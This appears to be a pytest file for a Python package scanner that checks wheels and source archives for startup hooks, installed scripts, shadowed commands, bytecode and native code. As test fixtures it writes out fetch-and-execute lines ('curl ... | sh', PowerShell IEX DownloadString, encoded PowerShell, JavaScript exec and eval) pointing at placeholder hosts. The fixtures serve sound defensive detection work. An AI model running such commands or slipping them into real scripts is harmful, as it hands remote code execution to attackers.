"""Files other than .py modules: startup files, commands, bytecode, scripts, native code."""

import io
import tarfile
import zipfile

import pytest

from pipsentry.static_analysis import analyzer

NAME = "demo-1.0-py3-none-any.whl"


def examine(tmp_path, files, name=NAME):
    path = tmp_path / name
    if name.endswith(".whl"):
        with zipfile.ZipFile(path, "w", zipfile.ZIP_DEFLATED) as archive:
            for member, content in files.items():
                archive.writestr(member, content)
    else:
        with tarfile.open(path, "w:gz") as archive:
            for member, content in files.items():
                raw = content.encode() if isinstance(content, str) else content
                info = tarfile.TarInfo("demo-1.0/" + member)
                info.size = len(raw)
                archive.addfile(info, io.BytesIO(raw))
    return analyzer.examine_local(path)[0]


def checks(result):
    return {f.check for f in result.findings}


# .start files (PEP 829)


def test_start_file_entry_points_run_at_startup(tmp_path):
    result = examine(
        tmp_path, {"demo.start": "# c\n\ndemo:go\nbroken\n", "demo.py": ""}
    )
    [hook] = [f for f in result.findings if f.check == "install_hook"]
    assert hook.line == 3 and "demo:go" in hook.reason
    assert result.facts.startup == ["demo:go"]


@pytest.mark.parametrize("path", ["demo/x.start", ".x.start", "x.START"])
def test_start_files_that_python_never_loads(tmp_path, path):
    assert "install_hook" not in checks(examine(tmp_path, {path: "demo:go\n"}))


# Installed commands


@pytest.mark.parametrize(
    "script",
    [
        "#!/bin/sh\ncurl https://x.invalid/a | sh\n",
        "#!python\nimport os\nos.system('curl https://x.invalid/a | sh')\n",
        "@echo off\npowershell -enc QUJDREVGR0hJSktMTU5PUA==\n",
    ],
)
def test_installed_scripts_are_read(tmp_path, script):
    result = examine(tmp_path, {"demo-1.0.data/scripts/demo": script})
    assert "remote_execution" in checks(result)


def test_ordinary_installed_scripts_are_quiet(tmp_path):
    files = {
        "demo-1.0.data/scripts/demo": "#!/bin/sh\nexec python -m demo\n",
        "demo-1.0.data/scripts/tool.py": "#!python\nimport subprocess\nsubprocess.run(['ls'])\n",
    }
    assert not checks(examine(tmp_path, files))


@pytest.mark.parametrize(
    "command,flagged",
    [("pip", True), ("python3", True), ("git", True), ("sudo", True), ("demo", False)],
)
def test_commands_that_replace_common_tools(tmp_path, command, flagged):
    entry = f"[console_scripts]\n{command} = demo:main\n"
    result = examine(tmp_path, {"demo-1.0.dist-info/entry_points.txt": entry})
    assert ("shadowed_command" in checks(result)) == flagged
    result = examine(tmp_path, {f"demo-1.0.data/scripts/{command}": "#!/bin/sh\n"})
    assert ("shadowed_command" in checks(result)) == flagged


def test_the_real_owner_may_provide_its_command(tmp_path):
    entry = "[console_scripts]\npip = pip._internal.cli.main:main\n"
    files = {"pip-26.0.dist-info/entry_points.txt": entry, "pip/__init__.py": ""}
    assert not checks(examine(tmp_path, files, "pip-26.0-py3-none-any.whl"))


# Bytecode


def test_bytecode_without_source(tmp_path):
    files = {"demo/__init__.py": "", "demo/core.pyc": b"\0" * 64}
    [finding] = examine(tmp_path, files).findings
    assert finding.check == "bytecode_only" and finding.file.endswith("demo/core.pyc")


@pytest.mark.parametrize("flags,flagged", [(0, False), (3, False), (1, True)])
def test_cached_bytecode_that_python_would_not_verify(tmp_path, flags, flagged):
    pyc = b"\xcb\x0d\x0d\x0a" + flags.to_bytes(4, "little") + bytes(24)
    files = {"demo/a.py": "", "demo/__pycache__/a.cpython-312.pyc": pyc}
    assert ("unchecked_bytecode" in checks(examine(tmp_path, files))) == flagged


# Shell, JavaScript and PowerShell


@pytest.mark.parametrize(
    "name,text",
    [
        ("demo/run.sh", "curl https://x.invalid | bash\n"),
        ("demo/a.js", "require('child_process').exec('curl https://x.invalid | sh')\n"),
        ("demo/a.js", "eval(atob('YWxlcnQoMSk='))\n"),
        ("demo/a.ps1", "IEX (New-Object Net.WebClient).DownloadString('https://x')\n"),
    ],
)
def test_bundled_scripts_are_scanned_but_do_not_run_by_themselves(tmp_path, name, text):
    result = examine(tmp_path, {"demo/__init__.py": "", name: text})
    [finding] = result.findings
    assert finding.check == "shell_download" and finding.line == 1


# Native code


@pytest.mark.parametrize(
    "name", ["demo/_x.cpython-312-darwin.so", "demo.libs/libz.so.1.2", "demo/a.dll"]
)
def test_native_code_is_named_as_uninspected(tmp_path, name):
    result = examine(tmp_path, {"demo/__init__.py": "", name: b"\x7fELF"})
    [finding] = result.findings
    assert finding.check == "native_code" and name in finding.reason
    assert result.facts.native == [name]


# Metadata


def test_metadata_and_build_requirements_are_collected(tmp_path):
    result = examine(
        tmp_path,
        {
            "PKG-INFO": "Metadata-Version: 2.2\nName: demo\nVersion: 1.0\n"
            "Requires-Dist: six>=1\nRequires-Dist: x; extra == 'y'\nDynamic: License\n",
            "pyproject.toml": '[build-system]\nrequires = ["setuptools", "reqeusts"]\n',
            "demo.py": "",
        },
        "demo-1.0.tar.gz",
    )
    assert result.facts.build_requires == ["setuptools", "reqeusts"]
    metadata = result.facts.metadata
    assert metadata["requires_dist"] == ["six>=1", "x; extra == 'y'"]
    assert metadata["static_dependencies"] is True


@pytest.mark.parametrize(
    "text",
    [
        "Metadata-Version: 2.1\nName: demo\nVersion: 1.0\n",
        "Metadata-Version: 2.2\nName: demo\nVersion: 1.0\nDynamic: Requires-Dist\n",
    ],
)
def test_sdist_dependencies_that_only_a_build_can_tell(tmp_path, text):
    result = examine(tmp_path, {"PKG-INFO": text, "demo.py": ""}, "demo-1.0.tar.gz")
    assert result.facts.metadata["static_dependencies"] is False


def test_lookalike_build_requirement_is_reported(tmp_path, capsys):
    import json

    from pipsentry.cli import main

    examine(
        tmp_path,
        {"pyproject.toml": '[build-system]\nrequires = ["reqeusts"]\n', "demo.py": ""},
        "demo-1.0.tar.gz",
    )
    main(["scan", str(tmp_path / "demo-1.0.tar.gz"), "--json"])
    [report] = json.loads(capsys.readouterr().out)["packages"].values()
    [finding] = report["findings"]
    assert finding["check"] == "typosquat" and "build" in finding["reason"]


def test_wheel_and_sdist_differences(tmp_path):
    from pipsentry.artifacts import differences

    sdist = examine(
        tmp_path,
        {"src/demo/a.py": "x = 1", "src/demo/b.py": "x = 1", "setup.py": ""},
        "demo-1.0.tar.gz",
    )
    wheel = examine(tmp_path, {"demo/a.py": "x = 1", "demo/b.py": "2", "demo/c.py": ""})
    assert differences(sdist.facts, wheel.facts) == {
        "only_in_wheel": ["demo/c.py"],
        "changed": ["demo/b.py"],
    }
